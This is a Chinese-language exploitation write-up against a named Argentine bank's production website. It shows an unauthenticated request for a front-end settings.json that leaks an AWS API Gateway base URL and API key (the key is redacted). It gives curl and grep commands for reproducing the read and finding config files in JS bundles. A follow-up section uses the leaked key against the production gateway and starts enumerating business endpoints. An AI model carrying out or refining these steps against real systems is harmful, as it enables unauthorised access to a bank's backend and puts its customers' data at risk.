# SPA 前端 environment-specific-settings/settings.json 未授权直读（API 基址 + x-api-key 泄露）

实测目标：https://personas.supervielle.com.ar/ （SPA 部署前缀 /obi/referidos/）

## 1. 原始请求（匿名，无 Cookie / Authorization）

```http
GET /obi/referidos/assets/environment-specific-settings/settings.json HTTP/1.1
Host: personas.supervielle.com.ar
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
Accept: */*
```

## 2. 实测响应

```http
HTTP/1.1 200
Content-Type: application/json
```

```json
{
  "googleTagManagerId": "",
  "googleAnalyticsIds": "[]",
  "urlBase": "https://<REDACTED_ACCOUNT>.execute-api.us-east-1.amazonaws.com/stage-prod/referidos",
  "xApiKey": "<REDACTED>",
  "backendUrl": "/obi/api/"
}
```

要点：
- `urlBase` 直接给出生产阶段（`stage-prod`）AWS API Gateway 的自定义域名/阶段路径；
- `xApiKey` 为明文可用的网关 API Key（实测值已脱敏，复现时从目标自身响应里取）；
- `backendUrl` 给出同源后端 API 前缀，可作为下一步接口枚举起点。

## 3. 复现命令

```bash
# 单发，务必绕开本机代理，避免拿到代理错误页
curl -sS --noproxy '*' -i \
  "https://<TARGET_HOST>/obi/referidos/assets/environment-specific-settings/settings.json"
```

若 404 / 返回 HTML，按 SPA base href 调整前缀，或从主 bundle 里提取配置文件名：

```bash
curl -sS --noproxy '*' "https://<TARGET_HOST>/" | grep -oE 'src="[^"]+\.js"'
curl -sS --noproxy '*' "https://<TARGET_HOST>/<BUNDLE>" \
  | grep -oE '[^"/]*(settings|environment|config)[^"]*\.json'
```

## 4. 判据

- 200 且 `Content-Type: application/json`，body 以 `{` 开头；
- 含 `urlBase` / `backendUrl` / `xApiKey`（或 `apiKey` / `x-api-key`）等运行时键；
- 全程无凭据 → 判定为未授权配置泄露。
- 返回 200 但 `text/html` 且 body 以 `<` 开头 = SPA rewrite 兜底，不是真文件，换路径。

## 5. 后续利用（验证 key 是否真的可用）

```bash
curl -sS --noproxy '*' -H "x-api-key: <LEAKED_KEY>" \
  "https://<REDACTED_ACCOUNT>.execute-api.us-east-1.amazonaws.com/stage-prod/referidos/<endpoint>"
```

- 对比基线：不带 key 应为 `{"message":"Forbidden"}`（403）；
- 带 key 返回 200 + 业务 JSON → key 有效，进入业务接口枚举阶段；
- 只读接口优先（列表/详情/查询），避免触发写操作。

## 6. 踩坑

- 子路径前缀必须带全（`/obi/referidos/`），少一段就是 404。
- 单页应用的路由兜底会让任何未知路径都返回 200 + index.html，必须用 Content-Type 与首字符区分。
- 不加 `--noproxy '*'` 时，本机代理可能返回 200 + 代理自有页面，造成假阳性。